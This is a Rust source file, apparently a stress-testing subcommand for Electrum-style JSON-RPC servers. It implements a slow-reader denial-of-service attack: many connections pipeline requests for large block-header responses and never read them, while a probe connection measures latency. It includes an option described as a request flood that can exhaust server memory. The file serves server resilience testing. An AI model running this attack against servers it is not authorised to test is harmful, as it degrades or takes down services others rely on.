//! Slow-reader attack: connections that pipeline requests but never read responses,
//! while a well-behaved probe connection measures latency of cheap calls.

use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};

use anyhow::{Context, Result};
use clap::Args;
use serde_json::{json, Value};

use super::{handshake, summary_ms, CLIENT_NAME, PROTOCOL};
use crate::client::{CallError, Client};
use crate::stats::Stats;
use crate::transport::Endpoint;
use crate::Common;

#[derive(Args, Clone, Debug)]
pub struct SlowReaderArgs {
    #[command(flatten)]
    pub common: Common,
    /// Number of slow (never-reading) connections.
    #[arg(short = 'S', long, default_value_t = 10)]
    pub slow: usize,
    /// Seconds to run with the slow connections active.
    #[arg(short = 'd', long, default_value_t = 30.0)]
    pub duration: f64,
    /// Seconds of probing before the slow connections start (baseline).
    #[arg(long, default_value_t = 2.0)]
    pub warmup: f64,
    /// Probe interval in milliseconds.
    #[arg(long, default_value_t = 100)]
    pub probe_interval_ms: u64,
    /// Probe call timeout in seconds.
    #[arg(long, default_value_t = 5.0)]
    pub probe_timeout: f64,
    /// Method the slow connections request (should produce a large response).
    #[arg(long, default_value = "blockchain.block.headers")]
    pub slow_method: String,
    /// JSON params for --slow-method.
    #[arg(long, default_value = "[0, 2016]")]
    pub slow_params: String,
    /// Requests per write on slow connections.
    #[arg(long, default_value_t = 10)]
    pub pipeline: usize,
    /// Requests per second per slow connection (0 = as fast as the socket accepts:
    /// a request flood that can exhaust the memory of servers that queue input).
    #[arg(long, default_value_t = 20.0)]
    pub rate: f64,
    /// Stop writing on a slow connection after this many bytes (0 = unlimited).
    #[arg(long, default_value_t = 16 << 20)]
    pub max_bytes: u64,
}

#[derive(Default)]
struct SlowResult {
    requests: u64,
    bytes: u64,
    dropped_after: Option<f64>,
    connect_failed: bool,
    /// A write was still blocked (server not reading) when the run ended.
    blocked_at_end: bool,
}

async fn slow_conn(
    ep: Endpoint,
    args: Arc<SlowReaderArgs>,
    params: Value,
    end: Instant,
) -> SlowResult {
    let mut res = SlowResult::default();
    let start = Instant::now();
    let Ok((mut writer, reader)) = ep.connect().await else {
        res.connect_failed = true;
        return res;
    };
    // Keep the read half alive but never poll it.
    let _reader = reader;
    let mut id: u64 = 0;
    let mut msg = |method: &str, params: &Value| {
        id += 1;
        json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params}).to_string()
    };
    let first = vec![msg("server.version", &json!([CLIENT_NAME, PROTOCOL]))];
    let mut pending = first;
    loop {
        let n = pending.len() as u64;
        let bytes: u64 = pending.iter().map(|m| m.len() as u64 + 1).sum();
        let left = end.saturating_duration_since(Instant::now());
        if left.is_zero() {
            break;
        }
        match tokio::time::timeout(left, writer.send_many(pending)).await {
            Err(_) => {
                res.blocked_at_end = true;
                break;
            }
            Ok(Err(_)) => {
                res.dropped_after = Some(start.elapsed().as_secs_f64());
                break;
            }
            Ok(Ok(())) => {
                res.requests += n;
                res.bytes += bytes;
            }
        }
        if args.max_bytes > 0 && res.bytes >= args.max_bytes {
            // Budget spent: stay connected without reading until the end.
            tokio::time::sleep_until(end.into()).await;
            break;
        }
        if args.rate > 0.0 {
            let pause = Duration::from_secs_f64(args.pipeline.max(1) as f64 / args.rate);
            tokio::time::sleep(pause.min(end.saturating_duration_since(Instant::now()))).await;
        }
        pending = (0..args.pipeline.max(1))
            .map(|_| msg(&args.slow_method, &params))
            .collect();
    }
    res
}

pub async fn run(args: SlowReaderArgs) -> Result<()> {
    let ep = args.common.endpoint()?;
    let slow_params: Value =
        serde_json::from_str(&args.slow_params).context("--slow-params is not JSON")?;
    let args = Arc::new(args);
    let stats = Stats::new();
    let probe_timeout = Duration::from_secs_f64(args.probe_timeout);
    let warmup = Duration::from_secs_f64(args.warmup);
    let run_for = Duration::from_secs_f64(args.duration);

    let mut probe = Client::connect(&ep, None, probe_timeout)
        .await
        .context("probe connect")?;
    handshake(&probe).await.context("probe handshake")?;

    let t0 = Instant::now();
    let slow_start = t0 + warmup;
    let end = slow_start + run_for;

    let slow_tasks: Vec<_> = (0..args.slow)
        .map(|_| {
            let (ep, args, params) = (ep.clone(), args.clone(), slow_params.clone());
            tokio::spawn(async move {
                tokio::time::sleep_until(slow_start.into()).await;
                slow_conn(ep, args, params, end).await
            })
        })
        .collect();

    let timeouts = AtomicU64::new(0);
    let reconnects = AtomicU64::new(0);
    let mut interval = tokio::time::interval(Duration::from_millis(args.probe_interval_ms.max(1)));
    interval.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
    let mut worst_during = 0f64;
    while Instant::now() < end {
        interval.tick().await;
        let phase = if Instant::now() < slow_start {
            "baseline"
        } else {
            "under-load"
        };
        for (method, params) in [
            ("server.ping", json!([])),
            ("blockchain.block.header", json!([0])),
        ] {
            let name = format!("probe[{phase}] {method}");
            let t = Instant::now();
            match probe.call_timeout(method, params, probe_timeout).await {
                Ok(_) => stats.record(&name, t.elapsed(), true),
                Err(CallError::Rpc(_)) => stats.record(&name, t.elapsed(), false),
                Err(e) => {
                    stats.fail(&name);
                    if matches!(e, CallError::Timeout) {
                        timeouts.fetch_add(1, Ordering::Relaxed);
                    }
                }
            }
            if phase == "under-load" {
                worst_during = worst_during.max(t.elapsed().as_secs_f64() * 1000.0);
            }
            if probe.is_closed() {
                reconnects.fetch_add(1, Ordering::Relaxed);
                if let Ok(c) = Client::connect(&ep, None, probe_timeout).await {
                    let _ = handshake(&c).await;
                    probe = c;
                }
            }
        }
    }

    let mut results = Vec::new();
    for t in slow_tasks {
        results.push(t.await?);
    }
    let dropped: Vec<f64> = results
        .iter()
        .filter_map(|r| r.dropped_after.map(|s| s * 1000.0))
        .collect();
    let stalled = results.iter().filter(|r| r.blocked_at_end).count();
    let extra = json!({
        "slow_connections": args.slow,
        "slow_connect_failed": results.iter().filter(|r| r.connect_failed).count(),
        "slow_dropped_by_server": dropped.len(),
        "slow_dropped_after": summary_ms(dropped),
        "slow_still_open_and_blocked": stalled,
        "slow_requests_written": results.iter().map(|r| r.requests).sum::<u64>(),
        "slow_bytes_written": results.iter().map(|r| r.bytes).sum::<u64>(),
        "probe_timeouts": timeouts.load(Ordering::Relaxed),
        "probe_reconnects": reconnects.load(Ordering::Relaxed),
        "probe_worst_under_load_ms": worst_during,
    });
    let params = json!({
        "slow": args.slow, "duration": args.duration, "warmup": args.warmup,
        "probe_interval_ms": args.probe_interval_ms, "probe_timeout": args.probe_timeout,
        "slow_method": args.slow_method, "slow_params": slow_params, "pipeline": args.pipeline,
        "rate": args.rate, "max_bytes": args.max_bytes,
    });
    let report = stats.report(
        "slow-reader",
        &ep.url,
        args.common.label.clone(),
        params,
        extra,
    );
    args.common.finish(report)
}
